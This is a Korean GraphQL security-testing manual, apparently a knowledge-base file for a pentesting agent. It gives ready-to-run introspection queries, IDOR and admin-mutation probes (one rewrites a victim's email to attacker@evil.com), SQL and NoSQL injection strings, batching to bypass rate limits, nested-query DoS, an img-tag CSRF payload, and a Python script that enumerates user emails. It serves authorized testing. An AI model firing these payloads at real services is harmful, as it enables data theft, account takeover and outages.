> 구조: 상반부는 원래 주선이고, 하반부는 보충 심화이다. 짧은 표에서 지목하지 않으면 현장 기준으로 자기성찰 / 권한 초과 id / 인젝션 / 배치를 본다. 전체를 통독할 필요는 없다.
>
> 작성 여부는 오직 `~/.grok/rules/vuln-report-format.md`만 따른다. Introspection은 schema만 있고 민감 필드가 없음 → 계속 필드/권한 초과/인젝션을 파야 한다.

## 1. 기존 지식 베이스

# GraphQL 보안 테스트 매뉴얼

## 1. GraphQL 식별

### 일반적인 엔드포인트 경로

```bash
# 표준 경로
/graphql
/graphiql
/v1/graphql
/api/graphql
/query
/gql

# 검사 방법
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __typename }"}'

# 반환 {"data":{"__typename":"Query"}} → GraphQL임을 확인
```

---

## 2. Introspection 쿼리(Schema 유출)

### 전체 Introspection 쿼리

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
              }
            }
          }
        }
      }
    }
  }
}
```

### 간소화된 Introspection

```bash
# 모든 타입 가져오기
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name } } }"}'

# 모든 쿼리 가져오기
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { queryType { fields { name } } } }"}'

# 모든 mutation 가져오기
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { mutationType { fields { name } } } }"}'
```

### Schema에서 정보 추출하기

```
주안점:
1. 관리자 전용 mutation: deleteUser, updateRole, banUser
2. 내부 필드: isAdmin, internalId, secretToken
3. 숨겨진 쿼리: adminUsers, internalLogs, debugInfo
4. 민감한 타입: CreditCard, BankAccount, PrivateMessage
```

---

## 3. 권한 초과 테스트

### 수평적 권한 초과

```graphql
# 다른 사람 정보 조회
query {
  user(id: "VICTIM_ID") {
    id
    email
    phone
    orders {
      id
      amount
    }
  }
}

# 다른 사람 데이터 수정 (검증만, 실제 실행 안 함)
mutation {
  updateUser(id: "VICTIM_ID", input: {email: "attacker@evil.com"}) {
    id
    email
  }
}
```

### 수직적 권한 상승

```graphql
# 일반 사용자가 관리자 mutation 호출
mutation {
  deleteUser(id: "TARGET_ID") {
    success
  }
}

mutation {
  promoteToAdmin(userId: "MY_ID") {
    user {
      id
      role
    }
  }
}
```

---

## 4. 인젝션 테스트

### SQL 인젝션

```graphql
# 매개변수에 SQL 주입
query {
  user(id: "1' OR '1'='1") {
    id
    username
  }
}

query {
  searchUsers(keyword: "admin' UNION SELECT password FROM users--") {
    username
    email
  }
}
```

### NoSQL 인젝션

```graphql
# MongoDB 주입
query {
  user(id: "{\"$ne\": null}") {
    id
    username
  }
}
```

---

## 5. 배치 쿼리 공격

### Query Batching(속도 제한 우회)

```bash
# 한 번의 요청으로 여러 쿼리 전송
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "{ user(id: \"1\") { email } }"},
    {"query": "{ user(id: \"2\") { email } }"},
    {"query": "{ user(id: \"3\") { email } }"},
    ...
    {"query": "{ user(id: \"1000\") { email } }"}
  ]'
```

### Alias 일괄 조회

```graphql
query {
  user1: user(id: "1") { email }
  user2: user(id: "2") { email }
  user3: user(id: "3") { email }
  ...
  user1000: user(id: "1000") { email }
}
```

---

## 6. 중첩 쿼리 DoS

```graphql
# 깊은 중첩으로 서버 리소스 소모
query {
  user(id: "1") {
    posts {
      comments {
        author {
          posts {
            comments {
              author {
                posts {
                  comments {
                    author {
                      id
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

# 순환 참조 DoS
query {
  user(id: "1") {
    friends {
      friends {
        friends {
          friends {
            friends {
              id
            }
          }
        }
      }
    }
  }
}
```

---

## 7. 필드 제안 활용

```bash
# 고의로 필드명을 잘못 입력해 "Did you mean" 오류로 필드 열거
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ user { passwrd } }"}'

# 응답에 다음이 포함될 수 있음: "Did you mean: password, passwordHash?"
# 이를 통해 숨겨진 필드를 발견
```

---

## 8. CSRF 테스트

### GET 요청 CSRF

```bash
# 일부 GraphQL 엔드포인트는 GET 요청을 지원
curl "https://target.com/graphql?query={user(id:\"1\"){email}}"

# GET을 지원하면 → CSRF를 구성할 수 있음
<img src="https://target.com/graphql?query=mutation{deleteUser(id:\"1\"){success}}">
```

### Content-Type 우회

```bash
# text/plain으로 CORS 프리플라이트 우회 시도
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: text/plain" \
  -d '{"query": "mutation { deleteUser(id: \"1\") { success } }"}'
```

---

## 9. 정보 유출

### 오류 정보 유출

```graphql
# 오류를 발생시켜 내부 정보 획득
query {
  user(id: "invalid_id_format_to_trigger_error") {
    id
  }
}

# 응답에 포함될 수 있음:
# - 데이터베이스 오류(SQL 문)
# - 내부 경로(/var/www/app/...)
# - 프레임워크 버전
```

### 디버그 모드 탐지

```bash
# 디버그 모드 활성화 여부 확인
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { directives { name } } }"}'

# @debug, @internal 등의 지시어가 반환되면 → 디버그 기능이 있을 수 있음
```

---

## 10. 도구 추천

### graphw00f（지문 인식）

```bash
# GraphQL 엔진 유형 식별
pip3 install graphw00f
graphw00f -t https://target.com/graphql
```

### InQL（Burp 플러그인）

```
기능:
- 자동 인트로스펙션
- 쿼리 템플릿 생성
- 일괄 테스트
- 스키마 시각화

설치: Burp → Extender → BApp Store → InQL Scanner
```

### graphql-voyager（Schema 시각화）

```bash
# 온라인 도구
https://graphql-kit.com/graphql-voyager/

# 로컬 실행
npm install -g graphql-voyager
voyager --introspection schema.json
```

### 자동화 테스트 스크립트

```python
import requests
import json

url = "https://target.com/graphql"
headers = {"Content-Type": "application/json"}

# Introspection
introspection_query = '{"query": "{ __schema { types { name } } }"}'
r = requests.post(url, headers=headers, data=introspection_query)
schema = r.json()

# 모든 유형 추출
types = [t['name'] for t in schema['data']['__schema']['types']]
print(f"발견 {len(types)}개 유형:")
for t in types:
    if not t.startswith('__'):  # 내장 유형 필터링
        print(f"  - {t}")

# 일괄 ID 열거
for user_id in range(1, 101):
    query = f'{{"query": "{{ user(id: \\"{user_id}\\") {{ id email }} }}"}}'
    r = requests.post(url, headers=headers, data=query)
    if r.status_code == 200 and 'email' in r.text:
        print(f"사용자 {user_id}: {r.json()}")
```

---

## 11. 방어 탐지

```bash
# 쿼리 깊이 제한 여부 확인
# 깊이 20의 중첩 쿼리를 전송하여 차단되는지 관찰

# 쿼리 복잡도 제한 여부 확인
# 100개 필드를 포함한 쿼리 전송

# 속도 제한 여부 확인
# 짧은 시간 내 동일 쿼리 100회 전송

# Introspection 비활성화 여부 확인
# __schema 쿼리 전송, 오류 반환 → 비활성화됨
```

---

## 2. 보충: graphql-and-hidden-parameters

### graphql-and-hidden-parameters

### GraphQL and Hidden Parameters — Introspection, Batching, and Undocumented Fields

## 1. GRAPHQL FIRST PASS

```graphql
query { __typename }
query {
  __schema {
    types { name }
  }
}
```

If introspection is restricted, continue with:

- field suggestions and error-based discovery
- known type probes like `__type(name: "User")`
- JS and mobile bundle route extraction

## 2. HIGH-VALUE GRAPHQL TESTS

| Theme | Example |
|---|---|
| IDOR | `user(id: "victim")` |
| batching | array of login or object fetch operations |
| hidden fields | admin-only fields exposed in type definitions |
| nested authz gaps | related object fields with weaker checks |

## 3. HIDDEN PARAMETER DISCOVERY

Look for:

- fields present in admin docs but not public docs
- `additionalProperties` or permissive schemas
- frontend code using richer request bodies than visible UI controls
- mobile endpoints carrying role, org, feature-flag, or internal filter fields

## 4. NEXT ROUTING

- If hidden fields affect privilege: [api authorization and bola](idor-test.md)
- If GraphQL batching changes auth or rate behavior: [api auth and jwt abuse](oauth-jwt-test.md)
- If endpoint discovery is incomplete: see `recon-methodology.md` and JS reverse (`js-reverse-guide.md`)
